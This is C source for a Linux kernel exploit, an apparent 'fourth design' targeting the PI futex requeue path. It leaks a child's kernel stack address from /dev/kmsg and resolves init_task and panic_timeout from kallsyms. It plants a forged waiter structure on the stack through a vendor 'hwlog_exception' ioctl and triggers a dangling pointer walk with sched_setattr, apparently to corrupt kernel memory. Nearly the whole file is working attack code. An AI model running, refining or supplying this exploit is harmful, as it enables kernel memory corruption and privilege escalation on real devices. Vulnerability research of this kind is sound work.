/* Stack-based A, fourth design -- correct deadlock topology.
 *
 * The -EDEADLK that leaves pi_blocked_on dangling must be produced INSIDE
 * futex_requeue(), by rt_mutex_start_proxy_lock() on the waiter of the task
 * being requeued.  So the requeue must be issued by a THIRD party, while the
 * blocked task and the target's owner are already deadlocked:
 *
 *   C2  (victim)   : owns `inner`, then waits on `park` with REQUEUE_PI -> `target`
 *   P   (owner)    : owns `target`, then blocks taking `inner`
 *   R   (parent)   : CMP_REQUEUE_PI(park -> target)
 *
 * When R runs, target's owner is P; P is blocked on inner whose owner is C2;
 * the chain P -> inner(C2) closes on the requeued task, so
 * __rt_mutex_start_proxy_lock returns -EDEADLK and remove_waiter() clears
 * R->pi_blocked_on instead of C2->pi_blocked_on.  C2's field stays pointing at
 * the dead waiter on C2's kernel stack.
 *
 * Then C2 wakes (ETIMEDOUT/EDEADLK), writes the carrier and calls
 * sched_setattr() on itself -> the walk dereferences A = C2_stack + 0x3870.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <linux/futex.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/sysmacros.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#ifndef SCHED_NORMAL
#define SCHED_NORMAL 0
#endif

#define EREC_WRITE_EVENT 0xad01
#define WAITER_OFF       0x380
#define BUF_BASE_OFF     0x3870

static long futex6(uint32_t *u, int op, uint32_t v, void *t, uint32_t *u2, uint32_t v3)
{ return syscall(__NR_futex, u, op, v, t, u2, v3); }

#define I_INNER   0      /* u32[0]  inner */
#define I_PARK    1      /* u32[1]  park  */
#define I_TARGET  2      /* u32[2]  target */
#define I_READY   3      /* u32[3]  flag  */
#define OFF_S1    64
#define OFF_BUF   128

static unsigned long long ksym(const char *name)
{
    FILE *f = fopen("/proc/kallsyms", "r");
    if (!f) return 0;
    char line[1024], type, sym[512];
    unsigned long long a, found = 0;
    while (fgets(line, sizeof line, f)) {
        if (sscanf(line, "%llx %c %511s", &a, &type, sym) != 3) continue;
        if (!strcmp(sym, name)) { found = a; break; }
    }
    fclose(f);
    return found;
}

static uint64_t read_stack_leak(int timeout_ms)
{
    int fd = open("/dev/kmsg", O_RDONLY | O_NONBLOCK);
    if (fd < 0) return 0;
    char b[8192];
    uint64_t found = 0;
    for (int i = 0; i < 400000 && timeout_ms > 0; i++) {
        ssize_t n = read(fd, b, sizeof b - 1);
        if (n <= 0) { if (errno == EAGAIN) { usleep(1000); timeout_ms--; continue; } break; }
        b[n] = 0;
        char *p = strstr(b, "task.stack: ");
        if (p) found = strtoull(p + 12, NULL, 16);
    }
    close(fd);
    return found;
}

static long read_panic(void)
{
    char b[64] = {0};
    int fd = open("/proc/sys/kernel/panic", O_RDONLY);
    if (fd < 0) return -1;
    read(fd, b, sizeof b - 1);
    close(fd);
    return strtol(b, NULL, 10);
}

struct pargs { uint32_t *target; uint32_t *inner; };

/* P: take `target`, then block taking `inner` (held by C2). */
static void *owner_thread(void *p)
{
    struct pargs *a = (struct pargs *)p;
    *a->target = 0;
    futex6(a->target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    __sync_synchronize();
    /* signal that target is owned before we block */
    futex6(a->inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);   /* blocks: C2 owns inner */
    return NULL;
}

int main(void)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    int sfd = open("/proc/sys/kernel/panic_on_oops", O_WRONLY);
    if (sfd >= 0) { write(sfd, "0\n", 2); close(sfd); }
    sfd = open("/proc/sys/kernel/print-fatal-signals", O_WRONLY);
    if (sfd >= 0) { write(sfd, "1\n", 2); close(sfd); }

    unsigned long long init_task = ksym("init_task");
    unsigned long long pt = ksym("panic_timeout");
    printf("[v4] init_task=%#llx panic_timeout=%#llx\n", init_task, pt);
    printf("[v4] panic(before)=%ld\n", read_panic());
    fflush(stdout);

    unsigned char *shm = mmap(NULL, 4096, PROT_READ|PROT_WRITE,
                              MAP_SHARED|MAP_ANONYMOUS, -1, 0);
    uint32_t *u32 = (uint32_t *)shm;

    /* 1. leak a child stack */
    pid_t c1 = fork();
    if (c1 == 0) { volatile int *p = (volatile int *)0x12345000; *p = 1; _exit(0); }
    uint64_t s1 = 0;
    for (int i = 0; i < 200 && !s1; i++) { s1 = read_stack_leak(100); if (!s1) usleep(20000); }
    int st; waitpid(c1, &st, 0);
    printf("[v4] leaked stack = %#llx\n", (unsigned long long)s1);
    if (!s1) return 1;
    fflush(stdout);
    *(uint64_t *)(shm + OFF_S1) = s1;

    /* 2. C2: owns inner, then waits on park -> target */
    pid_t c2 = fork();
    if (c2 == 0) {
        uint64_t sv = *(uint64_t *)(shm + OFF_S1);
        uint64_t A = sv + BUF_BASE_OFF;
        uint64_t x27 = pt - 0x18;
        unsigned char *buf = shm + OFF_BUF;

        memset(buf, 0, 1288);
        *(uint64_t *)(buf + 0x10) = x27;
        *(uint64_t *)(buf + 0x18) = init_task;
        *(uint64_t *)(buf + WAITER_OFF + 0x38) = A;
        *(uint32_t *)(buf + WAITER_OFF + 0x40) = 139;

        FILE *f = fopen("/proc/misc", "r");
        int minor = -1;
        if (f) { char l[256]; while (fgets(l, sizeof l, f))
                 if (strstr(l, "hwlog_exception")) sscanf(l, "%d", &minor); fclose(f); }
        if (minor < 0) _exit(6);
        mknod("/tmp/hwlog_exc", S_IFCHR|0666, makedev(10, minor));
        int fd = open("/tmp/hwlog_exc", O_RDWR);
        if (fd < 0) _exit(7);

        /* C2's main thread takes inner */
        futex6(u32 + I_INNER, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
        *(volatile int *)(u32 + I_READY) = 1;      /* inner is ours */
        __sync_synchronize();
        printf("[v4] C2 owns inner, A=%#llx\n", (unsigned long long)A); fflush(stdout);

        struct timespec ts;
        clock_gettime(CLOCK_REALTIME, &ts);
        ts.tv_sec += 5;
        long r = futex6(u32 + I_PARK, FUTEX_WAIT_REQUEUE_PI | FUTEX_CLOCK_REALTIME,
                        0, &ts, u32 + I_TARGET, 0);
        printf("[v4] C2 park wait -> %ld errno=%d (%s)\n", r, errno, strerror(errno));
        fflush(stdout);

        /* Write the carrier BEFORE blocking, so it is on the stack while the
         * dangling window is open.  The carrier content is what matters (the
         * ioctl copies it to a fixed stack offset). */
        ioctl(fd, EREC_WRITE_EVENT, buf);
        printf("[v4] C2 carrier written\n"); fflush(stdout);

        struct timespec ts2;
        clock_gettime(CLOCK_REALTIME, &ts2);
        ts2.tv_sec += 30;                 /* long wait: stay asleep */
        long r2 = futex6(u32 + I_PARK, FUTEX_WAIT_REQUEUE_PI | FUTEX_CLOCK_REALTIME,
                         0, &ts2, u32 + I_TARGET, 0);
        printf("[v4] C2 park wait -> %ld errno=%d (%s)\n", r2, errno, strerror(errno));
        fflush(stdout);
        for (;;) pause();
    }

    /* 3. P: own target, then block on inner */
    struct pargs pa = { u32 + I_TARGET, u32 + I_INNER };
    pthread_t h;
    pthread_create(&h, NULL, owner_thread, &pa);
    /* wait until C2 owns inner */
    for (int i = 0; i < 500; i++) {
        if (*(volatile int *)(u32 + I_READY)) break;
        usleep(10000);
    }
    usleep(200000);   /* let P take target and block on inner */

    /* 4. R (parent): the requeue that triggers -EDEADLK on C2's waiter */
    printf("[v4] parent CMP_REQUEUE_PI(park->target)\n"); fflush(stdout);
    long r = futex6(u32 + I_PARK, FUTEX_CMP_REQUEUE_PI, 1, (void *)1,
                    u32 + I_TARGET, 0);
    printf("[v4] parent requeue -> %ld errno=%d (%s)\n", r, errno, strerror(errno));
    fflush(stdout);

    /* Walk C2 from here: raising nice (lowering priority) needs no
     * CAP_SYS_NICE, only the same uid (check_same_owner). */
    usleep(150000);
    printf("[v4] parent sched_setattr on C2 (nice 19)\n"); fflush(stdout);
    struct { uint32_t size, pol; uint64_t fl; int32_t nice; uint32_t prio;
             uint64_t rt, dl, per; } at;
    memset(&at, 0, sizeof at);
    at.size = sizeof at; at.pol = SCHED_NORMAL; at.nice = 19;
    long sres = syscall(__NR_sched_setattr, c2, &at, 0);
    printf("[v4] parent sched_setattr -> %ld errno=%d (%s)\n", sres, errno, strerror(errno));
    fflush(stdout);
    usleep(200000);

    int died = 0;
    for (int i = 0; i < 120; i++) {
        int s2 = 0;
        if (waitpid(c2, &s2, WNOHANG) == c2) { died = 1; st = s2; break; }
        usleep(100000);
    }
    printf("[v4] child %s", died ? "exited" : "alive after 12s\n");
    if (died) printf(" status=%#x sig=%d\n", st, WIFSIGNALED(st) ? WTERMSIG(st) : 0);
    printf("[v4] panic(after)=%ld expected=%#lx\n",
           read_panic(), (unsigned long)(pt & 0xffffffffu));
    if (!died) kill(c2, SIGKILL);
    waitpid(c2, &st, 0);
    printf("[v4] done\n");
    return 0;
}
